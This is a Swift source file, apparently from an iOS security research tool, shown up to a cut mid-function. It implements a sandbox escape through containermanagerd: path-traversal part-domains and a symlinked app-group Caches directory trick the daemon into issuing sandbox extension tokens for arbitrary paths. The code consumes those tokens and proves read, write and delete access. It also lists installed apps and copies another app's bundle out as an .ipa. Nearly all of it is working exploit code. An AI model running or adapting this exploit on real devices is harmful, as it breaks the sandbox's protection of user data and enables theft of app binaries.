/**
 * [INPUT]: dlopen /usr/lib/system/libsystem_containermanager.dylib, libxpc and
 *          libSystem; call container_query_* and sandbox_extension_consume;
 *          FileManager.containerURL(forSecurityApplicationGroupIdentifier:).
 * [OUTPUT]: SandboxMCM.run(args:) — the `sbmcm` builtin (class-13 part-domain
 *           traversal, class-7 part-directory symlink with read/write proof
 *           (plus `ls=`/`rm=` post-consume listing and cleanup),
 *           `wqclean` restore, `matrix` — the class x part x partDomain x
 *           flags sweep that reports the sandbox-extension handle —, `apps` —
 *           LaunchServices installed-app listing —, `appipa` — mint the
 *           class-7 token for an app's Bundle container and pack a stored
 *           `.ipa` into our Documents — and `mutate` — build an MCM client
 *           from our audit token and drive `container_create_or_lookup_path`
 *           with a caller-supplied path, to test whether the daemon
 *           containment-checks the path on a mutating verb); SandboxPaths.run(args:) —
 *           the `sbmlist` builtin. No other symbols.
 * [POS]: sandbox-escape lane. Independent of the kernel R/W command set. It
 *        drives the containermanagerd query path and reports the real
 *        sandbox_extension_consume outcome, with a control on the same path so
 *        a result is evidence and not a guess.
 */
import Darwin
import Foundation

// The container-query escape (bad_query / worse_query): a sandboxed app builds
// an MCM query whose part-domain (class 13) or part-directory symlink (class 7)
// resolves out of the queried container; containermanagerd then issues a
// sandbox extension for the resolved path. Consuming that token widens our own
// profile.
enum SandboxMCM {

    private typealias Fn0P       = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias FnP64      = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias FnPP       = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias FnPC       = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>?) -> Void
    private typealias FnPtoP     = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias FnPtoC     = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    private typealias FnVoidP    = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias FnCtoP     = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
    private typealias FnConsume  = @convention(c) (UnsafePointer<CChar>?) -> Int64
    private typealias FnRelease  = @convention(c) (Int64) -> Int32

    /// Resolved MCM / libxpc / libSystem entry points for one call.
    private struct Libs {
        let create: Fn0P
        let setClass: FnP64
        let setIdents: FnPP
        let setFlags: FnP64
        let setPart: FnP64
        let setPartDomain: FnPC?
        let getResult: FnPtoP
        let getType: FnPtoP?
        let typeArray: UnsafeMutableRawPointer?
        let typeTable: [(name: String, ptr: UnsafeMutableRawPointer?)]
        let qfree: FnVoidP
        let copyToken: FnPtoC
        let xpcString: FnCtoP
        let xpcRelease: FnVoidP
        let consume: FnConsume
        let release: FnRelease?
    }

    private static func sym<T>(_ h: UnsafeMutableRawPointer, _ n: String, _ t: T.Type) -> T? {
        guard let s = dlsym(h, n) else { return nil }
        return unsafeBitCast(s, to: T.self)
    }

    private static func loadLibs() -> (Libs, [UnsafeMutableRawPointer])? {
        var handles: [UnsafeMutableRawPointer] = []
        guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL)
        else { return nil }
        handles.append(mgr)
        guard let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW) else { return nil }
        handles.append(xpc)
        guard let sys = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else { return nil }
        handles.append(sys)
        guard let create = sym(mgr, "container_query_create", Fn0P.self),
              let setClass = sym(mgr, "container_query_set_class", FnP64.self),
              let setIdents = sym(mgr, "container_query_set_group_identifiers", FnPP.self),
              let setFlags = sym(mgr, "container_query_operation_set_flags", FnP64.self),
              let setPart = sym(mgr, "container_query_operation_set_part", FnP64.self),
              let getResult = sym(mgr, "container_query_get_single_result", FnPtoP.self),
              let qfree = sym(mgr, "container_query_free", FnVoidP.self),
              let copyToken = sym(mgr, "container_copy_sandbox_token", FnPtoC.self),
              let xpcString = sym(xpc, "xpc_string_create", FnCtoP.self),
              let xpcRelease = sym(xpc, "xpc_release", FnVoidP.self),
              let consume = sym(sys, "sandbox_extension_consume", FnConsume.self) else {
            for h in handles { dlclose(h) }
            return nil
        }
        let libs = Libs(create: create, setClass: setClass, setIdents: setIdents,
                        setFlags: setFlags, setPart: setPart,
                        setPartDomain: sym(mgr, "container_query_operation_set_part_domain", FnPC.self),
                        getResult: getResult, getType: sym(xpc, "xpc_get_type", FnPtoP.self),
                        typeArray: dlsym(xpc, "_xpc_type_array"),
                        typeTable: [(name: "array", ptr: dlsym(xpc, "_xpc_type_array")),
                                    (name: "dictionary", ptr: dlsym(xpc, "_xpc_type_dictionary")),
                                    (name: "error", ptr: dlsym(xpc, "_xpc_type_error")),
                                    (name: "string", ptr: dlsym(xpc, "_xpc_type_string")),
                                    (name: "data", ptr: dlsym(xpc, "_xpc_type_data")),
                                    (name: "null", ptr: dlsym(xpc, "_xpc_type_null")),
                                    (name: "bool", ptr: dlsym(xpc, "_xpc_type_bool")),
                                    (name: "int64", ptr: dlsym(xpc, "_xpc_type_int64"))],
                        qfree: qfree, copyToken: copyToken,
                        xpcString: xpcString, xpcRelease: xpcRelease, consume: consume,
                        release: sym(sys, "sandbox_extension_release", FnRelease.self))
        return (libs, handles)
    }

    // Read up to `max` bytes of a path; nil on open failure.
    private static func peek(_ path: String, _ max: Int) -> [UInt8]? {
        let fd = open(path, O_RDONLY)
        if fd < 0 { return nil }
        defer { close(fd) }
        var buf = [UInt8](repeating: 0, count: max)
        let n = read(fd, &buf, max)
        if n < 0 { return nil }
        return Array(buf[0..<n])
    }

    private static func listDir(_ path: String, cap: Int = 40) -> (names: [String], err: Int32) {
        guard let d = opendir(path) else { return ([], errno) }
        defer { closedir(d) }
        var names: [String] = []
        while let e = readdir(d) {
            let n = withUnsafeBytes(of: e.pointee.d_name) { raw -> String in
                let p = raw.baseAddress!.assumingMemoryBound(to: CChar.self)
                return String(cString: p)
            }
            if n == "." || n == ".." { continue }
            names.append(n)
            if names.count >= cap { break }
        }
        return (names, 0)
    }

    /// One MCM query attempt with an explicit (class, part, partDomain, flags).
    /// code: 0 ok (token issued); -4 result came back but copy_sandbox_token was
    /// nil; -5 no result object; -8 getResult blocked past the wall clock;
    /// -9 result was not an xpc_array (calling copy_sandbox_token would trap).
    /// The class selects the daemon: 13 -> containermanagerd_system (system
    /// locations), 7 -> containermanagerd (app/app-group containers).
    private static func attemptQuery(
        _ l: Libs, cls: UInt64, identifier: String, part: UInt64,
        partDomain: String, flags: UInt64, seconds: Int
    ) -> (handle: Int64, code: Int, detail: String) {
        guard let q = l.create() else { return (-1, -3, "query-create-nil") }
        defer { l.qfree(q) }
        l.setClass(q, cls)
        guard let idp = l.xpcString(identifier) else { return (-1, -6, "xpc-string-nil") }
        l.setIdents(q, idp)
        l.setPart(q, part) // part 3 = Library/Caches, 4 = ?, 2 = Documents
        // Only call set_part_domain when a non-empty domain is requested.
        // worse_query leaves it unset (the empty-partDomain branch). NB the
        // earlier note here ("27.2+ canonicalizes the part dir with
        // realPathForURL:ifChildOfURL: and rejects a symlinked part") is NOT
        // supported by the shipped binaries: that selector has no query-path
        // caller in 24A446 or 24B156 (see
        // results/sbx_mcm_class7_rootcause_2026-12-11.md §5). If the set-domain
        // path is refused on device, the mechanism is elsewhere [I].
        if !partDomain.isEmpty {
            guard let spd = l.setPartDomain else {
                l.xpcRelease(idp); return (-1, -7, "set-part-domain-missing")
            }
            partDomain.withCString { spd(q, $0) }
        }
        l.setFlags(q, flags)
        let r = queryBounded(l, q: q, seconds: seconds)
        guard let res = r.result else {
            l.xpcRelease(idp)
            return (-1, r.blocked ? -8 : -5, r.blocked ? "getResult-BLOCKED" : "query-rejected(no-result)")
        }
        // `container_copy_sandbox_token` does `xpc_array_get_string` on the result
        // and traps in `_xpc_api_misuse` when it is not an array (observed SIGTRAP,
        // `VTDraw-2026-12-11-155647.ips`, from `runMatrix`). Gate on the real XPC
        // type first; code -9 marks the skip.
        if let gt = l.getType, let at = l.typeArray, gt(res) != at {
            l.xpcRelease(idp); return (-1, -9, "result-not-xpc-array")
        }
        guard let tok = l.copyToken(res) else {
            l.xpcRelease(idp); return (-1, -4, "copy-token-nil")
        }
        let h = l.consume(UnsafePointer(tok))
        free(tok); l.xpcRelease(idp)
        return (h, 0, "ok")
    }

    /// One class-13 bad_query attempt. code: 0 ok; -4 token nil; -5 no result.
    private static func attempt13(
        _ l: Libs, target: String, depth: Int, part: UInt64, flags: UInt64, identifier: String
    ) -> (handle: Int64, code: Int, detail: String) {
        attemptQuery(l, cls: 13, identifier: identifier, part: part,
                     partDomain: String(repeating: "../", count: depth) + target,
                     flags: flags, seconds: 8)
    }

    /// getResult can block forever when containermanagerd wedges on a symlinked
    /// part directory. Run it on a background thread with a wall-clock bound so
    /// the command still reports. An abandoned call leaks the thread.
    private static func queryBounded(
        _ l: Libs, q: UnsafeMutableRawPointer, seconds: Int
    ) -> (result: UnsafeMutableRawPointer?, blocked: Bool) {
        var res: UnsafeMutableRawPointer? = nil
        let sem = DispatchSemaphore(value: 0)
        DispatchQueue.global(qos: .userInitiated).async {
            res = l.getResult(q)
            sem.signal()
        }
        if sem.wait(timeout: .now() + .seconds(seconds)) == .timedOut {
            return (nil, true)
        }
        return (res, false)
    }

    /// Observe the path after an extension is held or released.
    private static func observe(_ path: String, _ tag: String) -> String {
        var isDir: ObjCBool = false
        if FileManager.default.fileExists(atPath: path, isDirectory: &isDir), isDir.boolValue {
            let (names, lerr) = listDir(path)
            return "  \(tag) opendir → \(names.count) entries (err=\(lerr)): \(names.prefix(16).joined(separator: " "))\n"
        } else if let b = peek(path, 32) {
            let hex = b.map { String(format: "%02x", $0) }.joined()
            return "  \(tag) read \(b.count)B: \(hex.prefix(96))\n"
        }
        return "  \(tag) open DENIED errno=\(errno)\n"
    }

    // MARK: - class 7 worse_query (part-directory symlink)

    static func cachesURL(group: String) -> URL? {
        guard let g = FileManager.default
            .containerURL(forSecurityApplicationGroupIdentifier: group) else { return nil }
        return g.appendingPathComponent("Library/Caches")
    }

    /// Restore <appGroup>/Library/Caches to an empty directory (undo a wq run).
    private static func runWQClean(_ args: [String]) -> String {
        let group = args.first.flatMap { $0.contains(".") ? $0 : nil } ?? "group.com.sptm-lab.sbx"
        guard let caches = cachesURL(group: group) else {
            return "sbmcm-wqclean: group '\(group)' container URL = nil\n"
        }
        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        do { try fm.createDirectory(at: caches, withIntermediateDirectories: false) }
        catch { return "sbmcm-wqclean: recreate failed: \(error)\n" }
        var isDir: ObjCBool = false
        let ok = fm.fileExists(atPath: caches.path, isDirectory: &isDir) && isDir.boolValue
        return "sbmcm-wqclean: group='\(group)' caches=\(caches.path) isDir=\(ok)\n"
    }

    /// With a consumed sandbox extension live, read a file from the target and,
    /// when `writeRel` is non-empty, write+read back one. Both paths are opened
    /// with the ordinary POSIX API, so a success here is the escape, not a
    /// bookkeeping artifact. `lsRel` enumerates a subdirectory and `rmRel`
    /// unlinks one (cleanup of a write probe) through the same extension.
    private static func ioProof(
        target: String, readRel: String, writeRel: String,
        lsRel: String = "", rmRel: String = ""
    ) -> String {
        var s = ""
        if !lsRel.isEmpty {
            let lp = target + "/" + lsRel
            let (names, lerr) = listDir(lp)
            s += lerr == 0
                ? "  LS \(lp) -> \(names.count) entries: \(names.prefix(20).joined(separator: " "))\n"
                : "  LS \(lp) -> DENIED errno=\(lerr)\n"
        }
        let rp = target + "/" + readRel
        if let b = peek(rp, 96) {
            let hexs = b.prefix(24).map { String(format: "%02x", $0) }.joined()
            s += "  READ \(rp) -> \(b.count) B  \(hexs)\n"
        } else {
            s += "  READ \(rp) -> DENIED errno=\(errno)\n"
        }
        if !rmRel.isEmpty {
            let dp = target + "/" + rmRel
            if unlink(dp) == 0 {
                s += "  RM \(dp) -> removed\n"
            } else {
                s += "  RM \(dp) -> DENIED errno=\(errno)\n"
            }
        }
        if !writeRel.isEmpty {
            let wp = target + "/" + writeRel
            let data = Array("sbmcm-escape-write-probe\n".utf8)
            let fd = open(wp, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
            if fd >= 0 {
                let n = data.withUnsafeBufferPointer { write(fd, $0.baseAddress, $0.count) }
                close(fd)
                if let back = peek(wp, 64) {
                    let txt = String(decoding: back, as: UTF8.self).trimmingCharacters(in: .whitespacesAndNewlines)
                    s += "  WRITE \(wp) -> \(n) B; readback=\"\(txt)\"\n"
                } else {
                    s += "  WRITE \(wp) -> \(n) B (readback denied errno=\(errno))\n"
                }
            } else {
                s += "  WRITE \(wp) -> DENIED errno=\(errno)\n"
            }
        }
        return s
    }

    /// worse_query Strategy 2: replace <appGroup>/Library/Caches with a symlink
    /// to `target`, query MCM class 7 (part 3, empty partDomain), consume the
    /// token, then restore the directory.
    private static func runWorseQuery(_ args: [String]) -> String {
        var target = "/private/var/mobile"
        var group = "group.com.sptm-lab.sbx"
        var flags: UInt64 = 0x0000008100000000
        var dry = false
        var readRel = ".com.apple.mobile_container_manager.metadata.plist"
        var writeRel = ""
        var lsRel = ""
        var rmRel = ""
        for a in args {
            if a == "dry" { dry = true }
            else if a.hasPrefix("/") { target = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq])
                let v = String(a[a.index(after: eq)...])
                if k == "group" { group = v }
                else if k == "flags" { flags = UInt64(v, radix: 16) ?? flags }
                else if k == "read" { readRel = v }
                else if k == "write" { writeRel = v }
                else if k == "ls" { lsRel = v }
                else if k == "rm" { rmRel = v }
            }
        }
        var out = "sbmcm-wq: uid=\(getuid()) group=\(group)\(dry ? " [dry]" : "")\n  target=\(target)\n"
        guard let caches = cachesURL(group: group) else {
            let cf = open(target, O_RDONLY); let ce = cf < 0 ? errno : 0; if cf >= 0 { close(cf) }
            out += "  group container URL = nil (App Group absent from signed entitlements)\n"
            out += "  CONTROL open(target)=\(cf >= 0 ? "OK" : "DENIED errno=\(ce)")\n"
            return out
        }
        out += "  caches=\(caches.path)\n"
        let cf = open(target, O_RDONLY); let ce = cf < 0 ? errno : 0; if cf >= 0 { close(cf) }
        out += "  CONTROL open(target)=\(cf >= 0 ? "OK" : "DENIED errno=\(ce)")\n"

        guard let (l, handles) = loadLibs() else { return out + "  symbol resolution failed\n" }
        defer { for h in handles { dlclose(h) } }

        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        do { try fm.createSymbolicLink(atPath: caches.path, withDestinationPath: target) }
        catch { return out + "  symlink create failed: \(error)\n" }
        out += "  symlink installed\n"

        if !dry {
            var handle: Int64 = -1
            if let q = l.create() {
                l.setClass(q, 7) // MCMSharedDataContainer -> containermanagerd
                if let idp = l.xpcString(group) {
                    l.setIdents(q, idp)
                    l.setPart(q, 3)
                    // NB: do not call container_query_operation_set_part_domain.
                    // An empty-but-set domain makes the daemon take the partDomain
                    // branch (realPathForURL:ifChildOfURL: canonicalization, which
                    // rejects a symlinked part dir); leaving it unset is the
                    // worse_query configuration.
                    l.setFlags(q, flags)
                    let r = queryBounded(l, q: q, seconds: 8)
                    if r.blocked {
                        out += "  getResult BLOCKED >8s (containermanagerd wedged on the symlink)\n"
                    } else if let res = r.result {
                        // Same non-array misuse guard as attemptQuery.
                        if let gt = l.getType, let at = l.typeArray, gt(res) != at {
                            let t = gt(res)
                            let names = l.typeTable.compactMap { $0.ptr == t ? $0.name : nil }
                            out += "  query non-array: type=\(names.first ?? "unknown") ptr=0x\(String(UInt(bitPattern: t), radix: 16))\n"
                        } else if let tok = l.copyToken(res) {
                            handle = l.consume(UnsafePointer(tok)); free(tok)
                            out += "  query accepted; token consumed handle=\(handle)\n"
                            if handle >= 0 {
                                out += ioProof(target: target, readRel: readRel,
                                               writeRel: writeRel, lsRel: lsRel, rmRel: rmRel)
                            }
                        } else { out += "  query returned a result but NO sandbox token\n" }
                    } else { out += "  query rejected (no result)\n" }
                    l.xpcRelease(idp)
                }
                l.qfree(q)
            }
            out += observe(target, "AFTER")
            if handle >= 0, let rel = l.release { _ = rel(handle) }
        }

        // Restore the group's Library/Caches whether or not the query ran.
        try? fm.removeItem(at: caches)
        try? fm.createDirectory(at: caches, withIntermediateDirectories: false)
        var isDir: ObjCBool = false
        let restored = fm.fileExists(atPath: caches.path, isDirectory: &isDir) && isDir.boolValue
        out += "  restored caches isDir=\(restored)\n"
        let cf2 = open(target, O_RDONLY); let ce2 = cf2 < 0 ? errno : 0; if cf2 >= 0 { close(cf2) }
        out += "  RELEASED recheck open(target)=\(cf2 >= 0 ? "OK" : "DENIED errno=\(ce2)")\n"
        return out
    }

    // MARK: - matrix sweep (class x part x partDomain x flags)
    /// Sweep the query parameter space against one target and report every
    /// combination where the daemon returns a container result. A `handle>=0`
    /// row is a live sandbox extension: read/write access to that path.
    /// `matrix <target> [flags=..] [parts=..] [depths=..] [classes=..] [id=..]`.
    private static func runMatrix(_ args: [String]) -> String {
        var target = "/private/var/mobile/Library/Preferences"
        var identifier = "systemgroup.com.apple.mobilegestaltcache"
        var flagsSet: [UInt64] = [0x0, 0x8000000000, 0x8100000000, 0x1000000000, 0x2000000000, 0x4000000000]
        var parts: [UInt64] = [2, 3, 4, 5, 6]
        var depths: [Int] = [0, 1, 2, 4, 8]
        var classes: [UInt64] = [13, 7]
        var bound = 4
        var group = "group.com.sptm-lab.sbx"
        for a in args {
            if a.hasPrefix("/") { target = a }
            else if let eq = a.firstIndex(of: "=") {
                let k = String(a[a.startIndex..<eq]); let v = String(a[a.index(after: eq)...])
                func nums() -> [UInt64] {
                    v.split(separator: ",").compactMap { tok in
                        tok.hasPrefix("0x") ? UInt64(tok.dropFirst(2), radix: 16) : UInt64(tok, radix: 10)
                    }
                }
                switch k {
                case "flags": flagsSet = nums()
                case "parts": parts = nums()
                case "depths": depths = v.split(separator: ",").compactMap { Int($0) }
                case "classes": classes = nums()
                case "id": identifier = v
                case "group": group = v
                case "bound": bound = Int(v) ?? bound
                default: break
                }
            }
        }

        guard let (l, handles) = loadLibs() else { return "sbmcm-matrix: symbol resolution failed\n" }
        defer { for h in handles { dlclose(h) } }

        var out = "sbmcm-matrix: uid=\(getuid())\n  target=\(target)\n  parts=\(parts) depths=\(depths)\n"
        out += "  flags=\(flagsSet.map { String(format: "0x%llx", $0) }.joined(separator: ","))\n"
        out += "  classes=\(classes)\n"

        var hits = 0, tokens = 0
        for cls in classes {
            // class 7 needs the app-group Library/Caches symlink precondition.
            var symlinked = false
            if cls == 7, let caches = cachesURL(group: group) {
                let fm = FileManager.default
                try? fm.removeItem(at: caches)
                do { try fm.createSymbolicLink(atPath: caches.path, withDestinationPath: target)
                     symlinked = true }
                catch { out += "  class7 symlink create failed: \(error)\n" }
            }
            let ident = cls == 7 ? group : identifier
            for part in parts {
                for depth in depths {
                    for flags in flagsSet {
                        let pd = cls == 7 ? "" : String(repeating: "../", count: depth) + target
                        let r = attemptQuery(l, cls: cls, identifier: ident, part: part,
                                             partDomain: pd, flags: flags, seconds: bound)
                        if r.handle >= 0, let rel = l.release { _ = rel(r.handle) }
                        if r.code != -5 {
                            hits += 1
                            if r.handle >= 0 { tokens += 1 }
                            out += "  cls=\(cls) part=\(part) depth=\(depth) flags="
                                + String(format: "0x%llx", flags)
                                + " -> handle=\(r.handle) code=\(r.code) \(r.detail)\n"
                        }
                    }
                }
            }
            if symlinked, let caches = cachesURL(group: group) {
                let fm = FileManager.default
                try? fm.removeItem(at: caches)
                try? fm.createDirectory(at: caches, withIntermediateDirectories: false)
            }
        }
        out += "  summary: \(hits) non-reject(s); \(tokens) token(s) issued\n"
        return out
    }

    // MARK: - installed-app enumeration + Bundle-container export

    /// Enumerate installed applications through LaunchServices. `bundleURL` is
    /// the on-disk Bundle container path. The class-7 mint is a path-shape check
    /// (proved: it mints for a Bundle-shaped path that does not exist), so this
    /// list is the address source the export walks.
    /// The class pointer must be a REAL ObjC class object. `NSClassFromString`
    /// returns a Swift metatype value; `unsafeBitCast` of it is not the class, and
    /// `objc_msgSend` on that stub faults reading `isa` at `FAR=0x310`
    /// (`VTDraw-2026-12-11-154618.ips`, receiver `0x140bac668`, in no loaded
    /// image). Resolve the class with the C runtime `objc_getClass`, and gate
    /// every call with `class_respondsToSelector` instead of a
    /// `respondsToSelector:` message. Receivers stay raw pointers; objects are
    /// re-wrapped with `Unmanaged.fromOpaque(_:).takeUnretainedValue()`.
    /// Diagnostic from the last `installedApps()` call, printed by `runApps`.
    private static var appsTrace = ""

    static func installedApps() -> [(id: String, name: String, url: String, type: String)] {
        _ = dlopen("/System/Library/Frameworks/CoreServices.framework/CoreServices", RTLD_NOW)
        _ = dlopen("/System/Library/PrivateFrameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW)
        guard let objcH = dlopen("/usr/lib/libobjc.A.dylib", RTLD_NOW),
              let msg = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend"),
              let getClassP = dlsym(objcH, "objc_getClass"),
              let objGetClassP = dlsym(objcH, "object_getClass"),
              let classRespondsP = dlsym(objcH, "class_respondsToSelector")
        else { return [] }

        typealias Send0 = @convention(c) (UnsafeMutableRawPointer, Selector) -> UnsafeMutableRawPointer?
        typealias Send1 = @convention(c) (UnsafeMutableRawPointer, Selector, UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias GetClass = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias ObjGetClass = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer?
        typealias ClassResponds = @convention(c) (UnsafeMutableRawPointer, Selector) -> Bool
        let send0 = unsafeBitCast(msg, to: Send0.self)
        let send1 = unsafeBitCast(msg, to: Send1.self)
        let getClass = unsafeBitCast(getClassP, to: GetClass.self)
        let objectGetClass = unsafeBitCast(objGetClassP, to: ObjGetClass.self)
        let classResponds = unsafeBitCast(classRespondsP, to: ClassResponds.self)

        /// `[obj respondsToSelector:sel]` without messaging a suspect pointer:
        /// resolve the object's class first, then ask the runtime. Works for both
        /// instances (class methods) and class objects (metaclass = class methods).
        func responds(_ obj: UnsafeMutableRawPointer, _ sel: Selector) -> Bool {
            guard let cls = objectGetClass(obj) else { return false }
            return classResponds(cls, sel)
        }

        var trace = ""
        guard let cls = "LSApplicationWorkspace".withCString({ getClass($0) }) else {
            appsTrace = "objc_getClass(LSApplicationWorkspace)=nil"
            return []
        }
        trace += "cls=0x\(String(UInt(bitPattern: cls), radix: 16))"
        let wsSel = sel_registerName("defaultWorkspace")
        let allSel = sel_registerName("allInstalledApplications")
        let allAppsSel = sel_registerName("allApplications")
        trace += " resp(ws)=\(responds(cls, wsSel))"
        guard let wsRaw = send0(cls, wsSel) else { appsTrace = trace + " defaultWorkspace=nil"; return [] }
        _ = Unmanaged<AnyObject>.fromOpaque(wsRaw).takeUnretainedValue() // keep ws alive
        trace += " ws=0x\(String(UInt(bitPattern: wsRaw), radix: 16))"
        trace += " resp(allInstalled)=\(responds(wsRaw, allSel)) resp(allApps)=\(responds(wsRaw, allAppsSel))"
        var arr: [AnyObject]? = nil
        if responds(wsRaw, allSel), let r = send0(wsRaw, allSel) {
            arr = Unmanaged<AnyObject>.fromOpaque(r).takeUnretainedValue() as? [AnyObject]
        }
        if arr == nil, responds(wsRaw, allAppsSel), let r = send0(wsRaw, allAppsSel) {
            arr = Unmanaged<AnyObject>.fromOpaque(r).takeUnretainedValue() as? [AnyObject]
        }
        guard let arr else { appsTrace = trace + " array=nil"; return [] }
        appsTrace = trace + " count=\(arr.count)"
        func str(_ o: AnyObject, _ sel: String) -> String {
            let raw = Unmanaged.passUnretained(o).toOpaque()
            let s = sel_registerName(sel)
            guard responds(raw, s), let vRaw = send0(raw, s) else { return "?" }
            let v = Unmanaged<AnyObject>.fromOpaque(vRaw).takeUnretainedValue()
            if let sv = v as? String { return sv }
            if let u = v as? URL { return u.path }
            return String(describing: v)
        }
        return arr.map { (str($0, "applicationIdentifier"), str($0, "localizedName"),
                          str($0, "bundleURL"), str($0, "applicationType")) }
    }

    private static func runApps(_ args: [String]) -> String {
        var out = "apps: uid=\(getuid())\n"
        // Direct probe: can this process see the Bundle directory at all?
        let bundleRoot = "/private/var/containers/Bundle/Application"
        do {
            let entries = try FileManager.default.contentsOfDirectory(atPath: bundleRoot)
            out += "  direct \(bundleRoot): \(entries.count) entries\n"
        } catch {
            out += "  direct \(bundleRoot): \(error)\n"
        }
        let apps = installedApps()
        out += "  trace: \(appsTrace)\n"
        out += "  count=\(apps.count)\n"
        guard !apps.isEmpty else {
            return out + "  LSApplicationWorkspace returned nothing (list filtered for this sandbox)\n"
        }
        for a in apps.sorted(by: { $0.id < $1.id }) {
            let onDisk = FileManager.default.fileExists(atPath: a.url)
            out += "  \(a.id)  [\(a.type)]  onDisk=\(onDisk)  \(a.url)\n"
        }
        return out
    }

    /// Public wrapper: the cryptid line for a Mach-O path (used by `selfpath`).
    static func cryptidLine(_ path: String) -> String { cryptidOf(path) }

    /// Read the main slice's LC_ENCRYPTION_INFO_64 cryptid: 0 = cleartext
    /// (sideloaded / system), non-zero = FairPlay ciphertext on disk.
    private static func cryptidOf(_ path: String) -> String {
        guard let d = try? Data(contentsOf: URL(fileURLWithPath: path)), d.count >= 32 else {
            return "(unreadable)"
        }
        func u32(_ o: Int) -> UInt32 {
            UInt32(d[o]) | (UInt32(d[o + 1]) << 8) | (UInt32(d[o + 2]) << 16) | (UInt32(d[o + 3]) << 24)
        }
        let magic = u32(0)
        if magic == 0xBEBAFECA { return "(fat binary — only arm64 supported)" }
        guard magic == 0xFEEDFACF else { return "(not MH_MAGIC_64: 0x\(String(magic, radix: 16)))" }
        let ncmds = Int(u32(16))
        var off = 32
        for _ in 0..<ncmds {
            guard off + 8 <= d.count else { break }
            let cmd = u32(off)
            let cmdsize = Int(u32(off + 4))
            if cmd == 0x2C, off + 20 <= d.count { // LC_ENCRYPTION_INFO_64
                let cryptid = u32(off + 16)
                return "cryptid=\(cryptid)"
                    + (cryptid == 0 ? " (cleartext)" : " (FairPlay-encrypted)")
            }
            if cmdsize <= 0 { break }
            off += cmdsize
        }
        return "cryptid=(no LC_ENCRYPTION_INFO_64)"
    }

    /// Mint the class-7 extension for a Bundle container and run `body(via)`
    /// while the `Caches` symlink is live. `via` is `<group>/Library/Caches`,
    /// which resolves to `bundlePath`; every read must go *through* it because
    /// the extension is keyed on that path. Returns `(body result, error)`;
    /// `error` is non-empty when setup failed and `body` never ran.
    static func withBundleAccess<T>(_ bundlePath: String, _ body: (String) -> T) -> (T?, String) {
        let fm = FileManager.default
        let group = "group.com.sptm-lab.sbx"
        guard let caches = cachesURL(group: group) else { return (nil, "group container URL = nil") }
        guard let (l, handles) = loadLibs() else { return (nil, "symbol resolution failed") }
        defer { for h in handles { dlclose(h) } }
        try? fm.removeItem(at: caches)
        do { try fm.createSymbolicLink(atPath: caches.path, withDestinationPath: bundlePath) }
        catch { return (nil, "symlink create failed: \(error)") }
        defer {
            try? fm.removeItem(at: caches)
            try? fm.createDirectory(at: caches, withIntermediateDirectories: false)
        }
        let via = caches.path
        var handle: Int64 = -1
        if let q = l.create() {
            l.setClass(q, 7)
            if let idp = l.xpcString(group) {
                l.setIdents(q, idp)
                l.setPart(q, 3)
                l.setFlags(q, 0x0000008100000000)
                let r = queryBounded(l, q: q, seconds: 8)
                if let res = r.result, let tok = l.copyToken(res) {
                    handle = l.consume(UnsafePointer(tok)); free(tok)
                }
                l.xpcRelease(idp)
            }
            l.qfree(q)
        }
        guard handle >= 0 else { return (nil, "NO token: containermanagerd refused this path") }
        defer { if let rel = l.release { _ = rel(handle) } }
        return (body(via), "")
    }

    /// `appipa <bundleID|/path/App.app> [outName]` — mint the class-7 token for
    /// the app's Bundle container and pack a stored-method `.ipa` (Payload/…
    /// layout) into our own Documents. The binary is copied as-is: for a
    /// sideloaded app (cryptid 0) that is a cleartext, usable image; for an App
    /// Store app the `__TEXT` stays FairPlay ciphertext (cryptid != 0).
    private static func runAppIPA(_ args: [String]) -> String {
        guard let query = args.first else {
            return "appipa: usage: appipa <bundleID|/path/App.app> [outName]\n"
        }
        let outName = args.count > 1 ? args[1] : ""
        var out = "appipa: uid=\(getuid())\n"

        var bundlePath: String
        if query.hasPrefix("/") {
            bundlePath = query
        } else if let hit = installedApps().first(where: { $0.id == query }) {
            bundlePath = hit.url
        } else {
            return out + "  no installed app id '\(query)' (run `apps`)\n"
        }
        out += "  bundle=\(bundlePath)\n"

        let fm = FileManager.default
        var appDir = (bundlePath as NSString).lastPathComponent
        if appDir.isEmpty { appDir = "App.app" }
        let docs = fm.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let ipaName = outName.isEmpty ? appDir.replacingOccurrences(of: ".app", with: "") + ".ipa" : outName
        let ipaURL = docs.appendingPathComponent(ipaName)
        try? fm.removeItem(at: ipaURL)

        let (result, err) = withBundleAccess(bundlePath) { via -> String in
            var body = ""
            if let exe = Bundle(path: via)?.executableURL?.lastPathComponent {
                body += "  executable=\(exe)  \(cryptidOf(via + "/" + exe))\n"
            } else {
                body += "  executable=(Info.plist unreadable with token)\n"
            }

            // Enumerate *through the symlink*: the extension authorizes the symlink
            // path, and the kernel resolves it to the Bundle container per lookup.
            var files: [String] = []
            let rootURL = URL(fileURLWithPath: via)
            if let en = fm.enumerator(at: rootURL,
                                      includingPropertiesForKeys: [.isDirectoryKey],
                                      options: [], errorHandler: nil) {
                let prefix = rootURL.path + "/"
                for case let u as URL in en {
                    let p = u.path
                    guard p.hasPrefix(prefix) else { continue }
                    var isDir: ObjCBool = false
                    if fm.fileExists(atPath: p, isDirectory: &isDir), !isDir.boolValue {
                        files.append(String(p.dropFirst(prefix.count)))
                    }
                }
            }
